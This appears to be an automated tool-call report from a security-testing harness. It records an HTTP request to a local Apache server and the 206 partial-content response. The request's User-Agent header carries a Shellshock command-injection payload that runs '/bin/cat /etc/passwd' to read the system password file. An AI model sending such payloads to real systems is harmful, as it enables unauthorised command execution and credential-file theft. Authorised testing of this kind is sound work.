# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: range_nullbyte_shellshock_comb
- **Call ID**: 3Ix19OTB1JCY3mTVTkhhYRHaukx

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Range: bytes=0-10
    User-Agent: () { :; }; /bin/cat /etc/passwd
https: auto
method: GET
redirect-times: 0
show-request: "yes"
timeout: 5
url: http://127.0.0.1:32829/icons/README
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32829/icons/README)
[info] request packet (117 bytes):
GET /icons/README HTTP/1.1
Host: 127.0.0.1:32829
User-Agent: () { :; }; /bin/cat /etc/passwd
Range: bytes=0-10


[info] remote 127.0.0.1:32829 is open
[info] dns: 114ns, connect: 227.795µs, server: 1.700775ms, total: 2.216363ms
[info] response: HTTP/1.1 206 Partial Content (body size: 11)
[info] request packet [size:117] saved to /home/djx/yakit-projects/temp/http-request-2799701082.txt
[info] response packet [size:260] saved to /home/djx/yakit-projects/temp/http-response-2663936840.txt
[info] response packet (260 bytes):
HTTP/1.1 206 Partial Content
Date: Fri, 04 Dec 2026 10:40:53 GMT
Server: Apache/2.4.25 (Debian)
Last-Modified: Tue, 28 Aug 2007 10:47:54 GMT
ETag: "13f4-438c034968a80"
Accept-Ranges: bytes
Content-Range: bytes 0-10/5108
Content-Length: 11

Public Doma
``````````

## STDERR

(empty)
